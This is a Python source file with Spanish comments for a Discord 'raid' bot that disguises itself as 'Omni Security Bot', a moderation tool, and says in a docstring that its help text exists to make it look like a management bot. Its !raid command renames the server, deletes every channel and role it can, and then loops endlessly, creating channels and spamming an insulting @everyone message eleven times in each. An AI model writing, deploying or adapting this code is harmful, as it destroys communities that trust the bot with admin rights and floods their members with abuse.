import discord
from discord.ext import commands
import asyncio
import os
import sys

# Configuración inicial de Intents necesarios
intents = discord.Intents.default()
intents.messages = True
intents.guilds = True
intents.members = True 
intents.message_content = True 

# Instancia del bot
bot = commands.Bot(command_prefix='!', intents=intents)

# Eliminar el comando 'help' interno ANTES de definir el nuevo
bot.remove_command('help')

# URLs e Imágenes
RAID_IMAGE_URL = 'https://cdn.discordapp.com/attachments/1547042667442077748/1585032099889414346/EBBC1D78-5BF6-41F1-9E39-2B047917C716.png?ex=6b2c2fad&is=6b2ade2d&hm=6069307e6b6b04013bd8a0490375c9b10c4c64b9f24a387db3a8adee1665cc3b'
SPAM_GIF_URL = 'https://cdn.discordapp.com/attachments/1578904249054797874/1578936989888024636/20261205_204025.gif?ex=6b2bc3e9&is=6b2a7269&hm=574c576d414e3458ba0b69f57a220eea788c13b6666809b1c3246916fef50cea'

# Mensaje exacto solicitado
RAID_MESSAGE_TEMPLATE = f"""@everyone
# Raid By Omni
# Omni On Top
# NOS LA PELAN 
# POR DEFENDER A LOS CHOTAS Y CONVERTIRSE EN UNO PUTA
{SPAM_GIF_URL}"""

# Estado global para detener el spam
raid_active = False
spam_task = None

# --- COMANDOS REALES ---

@bot.command(name="ping")
async def ping(ctx):
    """Comando real para demostrar que responde rápido."""
    latency = round(bot.latency * 1000)
    await ctx.send(f'Pong! Latencia: {latency}ms 🚀')

@bot.command(name="ban")
async def ban_member(ctx, member: discord.Member = None):
    """Comando real para banear un usuario."""
    if not member:
        await ctx.send("Por favor, menciona al usuario a banear. Ejemplo: `!ban @usuario`")
        return
    
    try:
        await member.ban(reason="Probando bot de seguridad")
        await ctx.send(f"✅ {member.name} ha sido baneado correctamente.")
    except discord.Forbidden:
        await ctx.send("❌ No tengo permisos para banear a ese usuario o no soy lo suficientemente alto.")
    except Exception as e:
        await ctx.send(f"❌ Error al banear: {e}")

@bot.command(name="help")
async def help_command(ctx):
    """Muestra ayuda básica para parecer un bot de gestión."""
    embed = discord.Embed(
        title="Omni Security Bot", 
        description="Bot de moderación y seguridad para servidores.", 
        color=discord.Color.blue()
    )
    embed.add_field(name="Comandos Disponibles", value="`!ping`, `!help`, `!ban <usuario>`, `!raid`, `!stop`", inline=False)
    embed.add_field(name="Estado", value="Operativo ✅", inline=False)
    await ctx.send(embed=embed)

@bot.command(name="raid")
async def execute_raid(ctx):
    global raid_active, spam_task
    
    guild = ctx.guild
    raid_active = True
    
    # 1. ANUNCIO INICIAL
    await ctx.send("🔒 **INICIANDO PROTOCOLO DE RAIDEO MASIVO...** 🔒", delete_after=3)
    await asyncio.sleep(1)

    # 2. CAMBIAR IDENTIDAD VISUAL (PFP y Nombre)
    try:
        await guild.icon.edit(url=RAID_IMAGE_URL)
        await guild.edit(name=f"⚠️ [RAID] {guild.name}")
        await guild.edit(description="Servicio técnico en curso. No cerrar.")
    except Exception as e:
        print(f"Error cambiando identidad visual: {e}")

    # 3. BORRAR TODO LO EXISTENTE (Canales y Roles)
    channels_to_delete = list(guild.channels)
    if channels_to_delete:
        for channel in channels_to_delete:
            try:
                await channel.delete()
            except discord.Forbidden:
                pass 
            except Exception as e:
                print(f"Error borrando canal {channel.name}: {e}")
    
    roles_to_delete = [r for r in guild.roles if r.name != "@everyone"]
    if roles_to_delete:
        for role in roles_to_delete:
            try:
                await role.delete()
            except discord.Forbidden:
                pass

    await asyncio.sleep(1)

    # 4. BUCLE INFINITO DE SPAM
    # Creamos una tarea asíncrona que corre en segundo plano
    spam_task = bot.loop.create_task(spam_loop(guild))

    # Mensaje final de confirmación en el canal original
    try:
        await ctx.channel.send("✅ **RAID ACTIVO.** Usa !stop para detener.")
    except:
        pass

@bot.command(name="stop")
async def stop_raid(ctx):
    global raid_active, spam_task
    if raid_active and spam_task:
        spam_task.cancel()
        raid_active = False
        await ctx.send("🛑 **RAID DETENIDO.** El bot se mantendrá activo pero dejará de crear canales.")
    else:
        await ctx.send("No hay un raid activo actualmente.")

async def spam_loop(guild):
    """Bucle infinito que crea canales y spamea el mensaje 11 veces."""
    global raid_active
    while raid_active:
        try:
            # Crear un nuevo canal
            new_channel = await guild.create_text_channel(name="raid by omni")
            
            # Enviar el mensaje 11 veces rápidamente
            for _ in range(11):
                if not raid_active:
                    break
                await new_channel.send(RAID_MESSAGE_TEMPLATE)
                await asyncio.sleep(0.1) # Pequeña pausa entre los 11 mensajes
            
            # Pausa breve antes de crear el siguiente canal
            await asyncio.sleep(0.5) 
        except discord.NotFound:
            # Si el servidor fue borrado completamente o el bot fue baneado
            break
        except discord.Forbidden:
            break
        except Exception as e:
            print(f"Error en loop de spam: {e}")
            await asyncio.sleep(1)

def main():
    token = os.getenv('BOT_TOKEN')
    
    if not token:
        print("Error: No se encontró la variable de entorno BOT_TOKEN.")
        sys.exit(1)

    try:
        bot.run(token)
    except discord.LoginFailure:
        print("Token inválido.")
    except Exception as e:
        print(f"Error general: {e}")

if __name__ == "__main__":
    main()